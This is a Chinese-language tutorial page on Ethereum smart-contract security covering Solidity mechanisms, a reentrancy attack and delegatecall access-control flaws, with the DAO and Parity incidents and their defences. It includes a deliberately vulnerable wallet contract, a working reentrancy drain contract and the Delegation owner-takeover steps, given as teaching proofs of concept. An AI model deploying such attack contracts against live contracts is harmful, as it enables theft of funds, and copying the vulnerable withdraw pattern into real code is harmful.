---
title: 0Kee Team 以太坊智能合约安全入门教程上篇：Solidity 基础机制、重入漏洞与访问控制漏洞原理复现
description: 基于 0Kee Team（360信息安全部）发布的实战教程，系统梳理以太坊智能合约核心机制（账户模型、Gas 限制、fallback 函数、转账方式对比、异常处理），并深度复现重入漏洞与访问控制漏洞的原理、攻击代码及真实案例。
category: blockchain-security
tags:
- 0Kee Team
- 以太坊
- 智能合约安全
- Solidity
- 重入漏洞
- 访问控制
- delegatecall
- The DAO
- Parity
- 漏洞复现
date: 2018-07-12
updated: '2026-11-19'
---
## 概述

本页面沉淀自 0Kee Team（360 信息安全部）发布的《以太坊智能合约安全入门了解一下（上）》教程。文章面向已具备基础 Solidity 知识的安全从业者，从**智能合约运行时核心机制**切入，重点剖析 **Reentrancy（重入漏洞）** 与 **Access Control（访问控制/delegatecall 滥用）** 两大高危漏洞类型，提供可在 Remix 中直接运行的最小化 PoC 代码，并关联 The DAO 硬分叉事件、Parity 多签钱包被盗等真实案例。

> **系列定位**：上篇奠定机制与两大核心漏洞基础；下篇（未收录于本库）将补全整数溢出、未校验返回值、拒绝服务、伪随机数、抢跑攻击、时间戳依赖、短地址攻击等其余漏洞类型。

---

## 一、 智能合约运行时核心机制

### 账户模型：外部账户 vs 合约账户

| 特性 | 外部账户 (EOA) | 合约账户 |
|------|----------------|----------|
| 控制方式 | 公私钥对 | 部署时预设的代码逻辑 |
| 余额 | 可持有 Ether | 可持有 Ether |
| 发起交易 | ✅ 可主动发起 | ❌ 仅在收到消息/交易时被动执行 |
| 代码存储 | 无 | 有（不可变） |
| 存储状态 | 无 | 有独立持久化存储 |

> **思考题**：合约账户是否拥有公私钥？若有，能否直接用私钥控制其余额？（答案：合约账户无私钥，仅由代码逻辑控制资金流转）

### 执行限制：Gas 与调用栈深度

- **Gas 机制**：每条 EVM 指令消耗固定 Gas，调用者需预付 Gas Limit。Gas 耗尽触发 `out of gas` 异常，**状态全量回滚**。
- **调用栈上限**：递归/嵌套调用深度 ≤ **1024 层**，超限即抛出异常。

### Fallback 函数：隐形入口

```solidity
// 仅允许存在一个，无参数、无返回值、不可显式调用
function () external payable { ... }
```

**触发场景**：
1. 向合约地址直接发送 Ether（需 `payable` 修饰）
2. 调用合约不存在的函数签名

> ⚠️ **安全提示**：绝大多数 Solidity 经典漏洞（重入、delegatecall 劫持、强制喂 Ether 等）均与 fallback 函数交互逻辑强相关。

### 三种转账方式的安全性对比

| 方法 | 失败行为 | Gas 传递 | 重入防护 | 推荐场景 |
|------|----------|----------|----------|----------|
| `address.transfer(amount)` | `revert()` 回滚 | 固定 2300 | ✅ 强防护 | 默认首选 |
| `address.send(amount)` | 返回 `false` | 固定 2300 | ✅ 强防护 | 需手动处理失败分支 |
| `address.call{value: amount}("")` | 返回 `false` | **全部可用 Gas** (可用 `gas()` 限制) | ❌ 无防护 | 复杂调用/需传递数据 |

> **历史教训**：早期大量合约使用 `send()` 却忽略返回值判断，导致转账失败后业务逻辑继续执行，造成资产逻辑不一致。

### 异常处理演进：`throw` → `revert/require/assert`

| 关键字 | 适用场景 | Gas 退还 | 备注 |
|--------|----------|----------|------|
| `require(condition, "msg")` | 输入校验、前置条件、外部调用返回值检查 | ✅ 剩余 Gas 退还 | Solidity ≥ 0.4.10 推荐 |
| `assert(condition)` | 不变量检查、永不应触发的内部错误 | ❌ 消耗全部 Gas | 触发表明存在 Bug |
| `revert("msg")` | 复杂条件回滚 | ✅ 剩余 Gas 退还 | 等价于早期 `throw` |
| `throw` | **已废弃** (≤ 0.4.10) | ❌ 消耗全部 Gas | 仅兼容旧代码 |

---

## 二、 漏洞现场还原：重入漏洞

### 原理速览

**核心成因**：**「外部调用先于状态变更」** —— 合约在 `call.value()` 发送 Ether 后，**未立即扣减用户余额**，攻击者在 fallback 中再次进入 `withdraw`，形成递归提取。

```mermaid
sequenceDiagram
    participant Attacker as 攻击合约
    participant Victim as 易受攻击合约
    Attacker->>Victim: deposit() 存入 1 ETH
    Attacker->>Victim: withdraw(1 ETH)
    Victim->>Attacker: call.value(1 ETH)() 触发 fallback
    Attacker->>Victim: fallback 中再次调用 withdraw(1 ETH)
    Note right of Victim: 余额未扣减，require 校验通过
    Victim->>Attacker: 再次发送 1 ETH
    loop 重复直到合约余额耗尽
    end
```

### 易受攻击合约：简易公共钱包

```solidity
pragma solidity ^0.4.21;

contract IDMoney {
    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw(address to, uint256 amount) public {
        require(balances[msg.sender] >= amount);
        require(address(this).balance >= amount);
        // ❌ 关键漏洞：外部调用在状态变更之前
        to.call.value(amount)();
        balances[msg.sender] -= amount;
    }

    function getBalance(address user) public view returns (uint256) {
        return balances[user];
    }
}
```

### 攻击合约实现

```solidity
pragma solidity ^0.4.21;

contract Attack {
    IDMoney public target;
    address public owner;

    constructor(address _target) public {
        target = IDMoney(_target);
        owner = msg.sender;
    }

    function attack() public payable {
        target.deposit.value(msg.value)(); // 先存入建立余额
        target.withdraw(address(this), msg.value); // 触发重入
    }

    // fallback 递归再入
    function () public payable {
        if (address(target).balance > 0) {
            target.withdraw(address(this), msg.value);
        }
    }

    function collect() public {
        owner.transfer(address(this).balance);
    }
}
```

### 真实案例：The DAO (2016)

- **损失**：~3.6M ETH（约占当时总供应量 14%）
- **直接后果**：以太坊硬分叉产生 **ETH / ETC** 两条链
- **根因**：`splitDAO` 函数中「发送奖励 → 更新用户余额」顺序颠倒，且使用 `call.value()` 无 Gas 限制

> **防御模式**：**Checks-Effects-Interactions (CEI)** —— 先校验、再修改状态、最后外部调用；或使用 `ReentrancyGuard` (OpenZeppelin) 互斥锁。

---

## 三、 漏洞现场还原：访问控制缺陷与 `delegatecall` 滥用

### 可见性关键字速查

| 关键字 | 外部调用 | 内部调用 | 继承访问 | 典型用途 |
|--------|----------|----------|----------|----------|
| `public` | ✅ | ✅ | ✅ | 对外接口、状态变量 getter |
| `external` | ✅ | ❌ (需 `this.f()`) | ✅ | 仅对外 API，节省 Gas |
| `internal` | ❌ | ✅ | ✅ | 内部逻辑、库函数 |
| `private` | ❌ | ✅ (仅本合约) | ❌ | 敏感状态变量 |

> **注意**：`private` 仅限制**代码层面**访问，链上数据任何人均可通过 `eth_getStorageAt` 读取。

### `call` vs `delegatecall` 上下文差异

```mermaid
graph LR
    A[合约 A] -->|call| B[合约 B]
    B -->|执行上下文: B<br>storage: B<br>msg.sender: A| B
    A -->|delegatecall| C[合约 C]
    C -.->|执行上下文: A<br>storage: A<br>msg.sender: 原始调用者| A
```

- `call`：**切换上下文**到目标合约，目标合约操作**自己的存储**
- `delegatecall`：**保持上下文**在调用者，**借用目标合约代码**操作**调用者的存储**（`msg.sender`/`msg.value` 不变）

### 经典靶场：OpenZeppelin CTF - Delegation

```solidity
pragma solidity ^0.4.21;

contract Delegate {
    address public owner;
    constructor(address _owner) public { owner = _owner; }
    function pwn() public { owner = msg.sender; }
}

contract Delegation {
    address public owner;
    Delegate delegate;
    constructor(address _delegateAddress) public {
        delegate = Delegate(_delegateAddress);
        owner = msg.sender;
    }
    function () public {
        if (delegate.delegatecall(msg.data)) {
            this;
        }
    }
}
```

**攻击向量**：
1. 攻击者构造 `msg.data = bytes4(keccak256("pwn()"))`
2. 调用 `Delegation` fallback → `delegatecall` 到 `Delegate.pwn()`
3. **在 `Delegation` 存储槽 0 写入 `msg.sender`**，覆盖 `owner`

### 真实案例：Parity 多签钱包 (2017)

| 事件 | 细节 |
|------|------|
| **第一次被盗 (2017-07)** | `initWallet` 未加 `initializer` 修饰，任意地址可初始化 `owner` → 窃取 15 万 ETH |
| **第二次冻结 (2017-11)** | `library` 合约被普通用户 `suicide` 销毁，所有指向该库的钱包**永久冻结** ~50 万 ETH |
| **核心原因** | `delegatecall` 指向可被任意初始化/销毁的库合约，且**权限控制缺失** |

> **最佳实践**：
> - 升级代理模式请使用 **EIP-1967 / OpenZeppelin Upgrades** 标准实现
> - `delegatecall` 目标合约**必须不可销毁、不可重复初始化**
> - 关键权限变更需 **多签 + 时间锁** 双重保护

---

## 四、 交叉引用与延伸阅读

### 本库相关页面

- [[ethereum-smart-contract-vulnerability-types]] — 系统性漏洞分类体系（九大类），含本文两类漏洞的标准化定义与防范清单
- [[blockchain-smart-contract-reverse-engineering-intro]] — 字节码层面逆向分析入门，适合进阶审计无源码合约
- [[sim-token-airdrop-vulnerability-analysis]] — 真实项目 `initialize()` 逻辑缺陷导致空投薅羊毛的完整复现
- [[solidifi-smart-contract-static-analysis-evaluation]] — 六大主流静态分析工具在注入漏洞基准集上的检出率对比

### 官方与社区权威资源

- Solidity 官方文档：[Fallback Function](https://docs.soliditylang.org/en/latest/contracts.html#fallback-function)
- ConsenSys 最佳实践：[Send vs Transfer vs Call](https://consensys.github.io/smart-contract-best-practices/recommendations/#be-aware-of-the-tradeoffs-between-send-transfer-and-callvalue)
- DASP Top 10 (2018)：<https://www.dasp.co/>
- OpenZeppelin Contracts 库：<https://github.com/OpenZeppelin/openzeppelin-contracts>（含 `ReentrancyGuard`, `Ownable`, `Proxy` 等生产级组件）

---

## 五、 结语与下篇预告

本页确立了以太坊智能合约安全审计的**「机制认知 → 漏洞建模 → 代码复现 → 真实案例」**四步法。下篇将继续复现：

1. **Arithmetic Issues** — 整数溢出/下溢 (Solidity < 0.8 需 `SafeMath`)
2. **Unchecked Return Values** — `send/call/delegatecall` 返回值忽略
3. **Denial of Service** — Gas 耗尽、恶意受益人阻塞、外部调用失败
4. **Bad Randomness** — `blockhash`/`timestamp` 可预测性
5. **Front Running** — 抢跑/夹击攻击与 commit-reveal 缓解
6. **Time Manipulation** — 时间戳依赖风险
7. **Short Address Attack** — 编码填充截断导致参数篡改

> **实战建议**：将本页 PoC 代码导入 **Remix IDE** 或 **Foundry/Hardhat** 测试网络，逐步单步调试 `call` 与 `delegatecall` 的存储槽变化，建立「代码-存储-执行」三位一体的审计直觉。

---

## 附录：版本记录

| 版本 | 日期 | 变更摘要 |
|------|------|----------|
| 1.0 | 2018-07-12 | 初版归档，覆盖机制详解、重入、访问控制两大漏洞类型 |

## 来源

- [360安全应急响应中心-201408-202303_191](../sources/360安全应急响应中心-201408-202303_191.md)
